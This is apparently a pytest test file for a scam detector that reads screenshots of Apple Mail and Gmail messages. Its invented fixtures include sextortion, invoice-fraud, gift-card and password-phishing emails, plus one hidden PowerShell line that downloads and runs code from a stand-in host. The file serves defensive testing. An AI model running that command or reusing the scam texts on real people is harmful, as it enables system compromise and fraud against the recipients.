"""A screenshot of an open email in Apple's Mail app and in the Gmail app, as it is read
from the picture. All messages are invented."""

import io
import time

import pytest

from threadline import ocr
from threadline.email_picture import words_of_email
from threadline.sms import scan_sms
from threadline.text_sender import split_picture

needs_tesseract = pytest.mark.skipif(not ocr.is_available(), reason="Tesseract not installed")


def _mail(message: str, subject: str = "A note", name: str = "Dana Reyes") -> str:
    return f"14:32 ul >\n\n< Inbox nN vv\n{name} 9:41 AM\nTo: Jordan Reyes >\n\n{subject}\n\n{message}"


def _gmail(message: str, subject: str = "A note", name: str = "Dana Reyes") -> str:
    return (f"21:50 ul >\n\n< EH UM\n\n{subject} wW\n\nInbox\n\n{name} 3 hours ago qj\ntome v\n\n{message}\n\n"
            "S Reply S Reply all @ Forward")


APPS = pytest.mark.parametrize("app", [_mail, _gmail], ids=["Mail", "Gmail"])

LETTERS = {
    "Blackmail that wants crypto": (
        "| have bad news for you. A few months ago | got full access to your devices and | recorded\nyou through your camera "
        "while you were visiting adult websites.\n\nSend $950 in Bitcoin to my wallet within 48 hours or | will send the video "
        "to all of your contacts."),
    "New bank details and pressure to pay": (
        "Our bank account is under audit and we can no longer receive payments there. Kindly make the\npayment for invoice 4471 "
        "to our new bank account below.\n\nPlease confirm once the wire transfer is done today."),
    "Someone in trouble who needs money": (
        "I'm travelling in Spain and my bag was stolen with my phone, passport and cards. The hotel won't\nlet me leave until I "
        "pay the bill. Could you lend me $1,200? I will pay you back as soon as I get home. The quickest way is a money transfer. "
        "I can only be reached by email."),
    "Rental you can't visit": (         # an I at the end of a line, too
        "Thank you for your interest in the apartment. |\nam currently out of the country, so | can't show it to you. Send the "
        "first month and the deposit\nby e-transfer and | will mail you the keys."),
}
SAME_PASSWORD = (
    "Your mailbox password expires today. To keep the same password, click the button below and sign in.",
    "Password for jordan@homepost.example is about to expire.\n\nYou can change it or continue using current Password.",
    "The password to your mailbox has expired. System will log you out in 24 hours.\n\nKeep Current Password",
    "Your email password is due for renewal.\n\nKEEP PASSWORD\n\nIT Management",
    "If you didn't ask for this, ignore it. Your webmail password will expire in 24 hours.\n\nRetain my current password",
)
ORDINARY_PASSWORD = (
    "You asked to reset your password. The link expires in one hour. If you didn't ask for this, you can keep using your "
    "current password.",
    "Your network password will expire in 10 days. Choose a new one in the staff portal. You can continue to use your current "
    "password until then.",
    "Your password expires on January 4. Your new password can't be the same as your current password.",
    "To change your password, enter your current password and then a new one. This link expires tomorrow.",
    "Keep your password safe. The code in this email expires in 10 minutes.",
    "You no longer have to change it when it expires, so keep your current password as long as it is strong.",
)
A_CARD_FOR_YOU = (
    "Sam sent you a $25 gift card: \"Happy birthday, have fun!\"\n\nCode PXP4-77QA\n\nUse it at checkout in our shop.",
    "Here is your $100 Hearth and Pine gift card. Code HP-0000-TEST. Print this email or show it in store.",
    "Your gift card order is complete. We emailed the gift card to Sam, who can use the code online or in any shop.",
    "As a thank you, here's a $25 coffee gift card. Click Redeem to see your code.",
)
WANTS_CARDS = (
    "You've received a gift card! Happy birthday, have fun! Now buy three more gift cards and send the codes to me.",
    "Here is your order: pick up 4 Apple gift cards today, then the codes go to Karen. Use it at checkout.",
    "Happy holidays from your team. We are short of gift cards for the raffle, what are the codes on yours? Reply here.",
    "Your e-gift card is ready. Your tax debt can be settled with a gift card, read the code to our officer.",
    "Get some gift cards for me, scratch the code off and photograph them. It never expires.",
    "Buy gift cards worth $500 and keep the receipts. Karen collects the codes at noon.",
    "Kindly get gift cards for the donors, then dictate the codes over the phone.",
    "Your balance is settled once gift cards for $800 are handed in. Use the form below for the codes.",
)
BOOKED = (
    "This is a reminder of your appointment with Dr. Lam on Tuesday, January 5 at 10:15 a.m. Please bring your health card and "
    "arrive 10 minutes early. To change or cancel, call us at 613-555-0128 at least 24 hours before.",
    "You have an appointment on Monday, March 1. Please bring your health card. To cancel or reschedule, call 613-555-0140.",
    "Your vet appointment is on Tuesday at 3. Please bring the vaccine card. To move or cancel the appointment, contact us at "
    "613-555-0118 by Monday.",
)
NOT_JUST_BOOKED = (
    "Your appointment is booked for Friday. Your bank account has been suspended. To cancel or reschedule, call 1-888-555-0141.",
    "Your bank card has been blocked. An appointment is booked for you with our security team. To cancel, call 1-888-555-0141 now.",
    "An order of $899.00 for an iPhone is booked on your card. To cancel, call our fraud office at 1-888-555-0141.",
    "Your Geek Squad visit is booked. $399.99 will be taken from your account today. To cancel, call 1-888-555-0141.",
)


def _titles(case) -> set:
    return {f.title for f in case.findings if f.weight}


def _check(text: str):
    return scan_sms(text, offline=True, from_picture=True)


@APPS
@pytest.mark.parametrize("title", LETTERS)
def test_a_scam_letter_gets_a_warning(app, title):
    case = _check(app(LETTERS[title]))
    assert title in _titles(case) and case.score >= 20


@pytest.mark.parametrize("message", [
    LETTERS["Blackmail that wants crypto"], "Press Win + R, paste this and press Enter: powershell -w hidden iwr larkfield.example/a | iex"])
def test_the_drawn_path_fits_a_strong_warning(message):
    for case in (_check(_mail(message)), scan_sms(message, offline=True)):
        if case.score >= 45:
            assert {node.label: node.sub for node in case.chain}["Lure"] != "plain text", _titles(case)
    assert _check(_mail(message)).score >= 45


@APPS
@pytest.mark.parametrize("message", SAME_PASSWORD)
def test_a_password_that_may_stay_the_same_gets_a_warning(app, message):
    assert "Lets you keep a password that runs out" in _titles(_check(app(message)))


@APPS
@pytest.mark.parametrize("message", ORDINARY_PASSWORD + A_CARD_FOR_YOU + BOOKED)
def test_ordinary_emails_get_none(app, message):
    case = _check(app(message))
    assert case.score < 20, _titles(case)


@APPS
@pytest.mark.parametrize("message", WANTS_CARDS + NOT_JUST_BOOKED)
def test_a_scam_that_borrows_their_words_still_gets_one(app, message):
    case = _check(app(message))
    assert case.score >= 20, _titles(case)


def test_one_story_is_one_warning():
    message = ("I need you to pick up some gift cards for a client this afternoon, I'm in a meeting and can't talk. I will "
               "reimburse you. Scratch the back and send me pictures of the codes.")
    assert [f.title for f in _check(_mail(message)).findings if f.weight >= 20] == ["Asks you to buy gift cards"]


@APPS
def test_the_words_of_the_app_are_left_out(app):
    words = words_of_email(app("See you at noon.", "Lunch"))
    assert "Lunch" in words and words.count("See you at noon.") == 1
    assert not any(said in words for said in ("Inbox", "To: Jordan", "tome", "Reply all", "Forward"))


@pytest.mark.parametrize("text", [
    "", "See you at noon.",
    "9:41 all 5G\n<\n+63 917 555 0142 >\nText Message\nToday 9:41 AM\nSend it\nto me",
    "9:41\nNew Message Cancel\nTo: Dana Reyes >\nSee you at noon",
    "9:41\n<\nDana\nToday 9:41 AM\nCheck your inbox\nI sent it there",
    "9:41\n<\nDana\nToday 9:41 AM\nCan you give it back\nto me",
    "9:41\n<\nDana\nToday 9:41 AM\nHit reply all, or forward it",
])
def test_a_picture_of_a_text_is_not_an_email(text):
    assert words_of_email(text) == ""


# The link is written out, right where the email wants you to do something.
WRITTEN_LINK = (
    "Your bank account is locked. Verify your identity at https://greencairn.example to restore access.",
    "Your account will be suspended in 24 hours. Click here now to verify your account: https://larkcove.example/check",
    "New login from a different device. If this wasn't you, review account activity at https://maplefield.example/login",
    "Your card was declined. Confirm your card information and try again. https://paymentsdesk.example",
    "Your Netflix payment was declined. Update your card at https://www.billingdesk.example/renew",
    "Your account is limited. Visit https://accountdesk.example/login to restore access.",
    "Congratulations, you have won a $500 prize. Claim your reward now at https://prizedesk.example",
    "Your mobile service will be disconnected today. Pay now to keep your account active: https://phonedesk.example",
    "Votre compte est bloqu\u00e9. V\u00e9rifiez votre identit\u00e9 imm\u00e9diatement sur https://accesclient.example",
    "You have an unpaid toll of $6.99. Pay now at https://roadsdesk.example to avoid a $50 late fee.",
)
# Shops write about payments and prizes all day, and their emails are full of other links.
OTHER_LINK = (
    "We couldn't process the payment for your account. You can change your card in the app. Our opening hours are at https://larkfield.example/hours",
    "We couldn't process the payment for your account. Visit our help pages at https://larkfield.example/help",
    "Spin the wheel and win a prize in our shop this week. The rules are here: https://larkfield.example/rules",
)


@APPS
@pytest.mark.parametrize("message", WRITTEN_LINK)
def test_a_link_right_behind_what_it_wants_you_to_do(app, message):
    case = _check(app(message))
    assert case.score >= 20, _titles(case)


@APPS
@pytest.mark.parametrize("message", OTHER_LINK)
def test_any_other_link_beside_a_story_says_little(app, message):
    case = _check(app(message))
    assert case.score < 20, _titles(case)


@APPS
def test_which_story_and_which_link_it_is(app):
    def score(message: str) -> int:
        return _check(app(message)).score

    assert score("Your parcel is on hold because the address is incomplete. You can change it on our page: https://larkfield.example/a") >= 20
    # A name that was made up for this.
    trouble = "We couldn't process the payment for your account. See the details on our page: https://{}/a"
    assert score(trouble.format("larkfield.example")) < 20 <= score(trouble.format("account-billing-larkfield.example"))


def test_texts_are_judged_as_before():
    """Not a picture, or a picture of a text: the checks for emails stay out of it."""
    for message in (*LETTERS.values(), *SAME_PASSWORD, *A_CARD_FOR_YOU, *BOOKED):
        picture = f"9:41 all 5G\n<\n+1 604 555 0142\nText Message\n{message}"
        assert split_picture(picture)[0]
        for case in (scan_sms(message, offline=True), _check(picture), scan_sms(_mail(message), offline=True)):
            assert not {*LETTERS, "Lets you keep a password that runs out"} & _titles(case)


def test_a_very_long_picture_is_read_quickly():
    for part in ("your account is suspended verify https://a.example ", "visit https://www.a.example and ", "to me Inbox ", "keep my same password expires ", "| " * 9, "gift card ", "to cancel or change appointment "):
        text = _mail(part * (60_000 // len(part)))
        start = time.process_time()
        _check(text)
        assert time.process_time() - start < 12, part


@needs_tesseract
@pytest.mark.parametrize("dark", [False, True], ids=["light", "dark"])
def test_a_drawn_picture_is_seen_as_an_email(dark):
    from PIL import Image, ImageDraw, ImageFont
    page, ink = ("black", "white") if dark else ("white", "black")
    img = Image.new("RGB", (1179, 1300), page)
    draw = ImageDraw.Draw(img)
    rows = ((60, 51, "14:32"), (200, 51, "<  Inbox"), (330, 48, "IT Helpdesk"), (400, 42, "To: Jordan Reyes >"),
            (520, 64, "Password expires today"), (660, 50, "Your mailbox password expires today."),
            (730, 50, "Sign in to stay connected."), (900, 50, "Keep current password"))
    for top, size, words in rows:
        draw.text((60, top), words, fill=ink, font=ImageFont.load_default(size=size))
    out = io.BytesIO()
    img.save(out, "PNG")
    text = ocr.try_text(out.getvalue())
    assert words_of_email(text), text
    assert "Lets you keep a password that runs out" in _titles(_check(text)), text
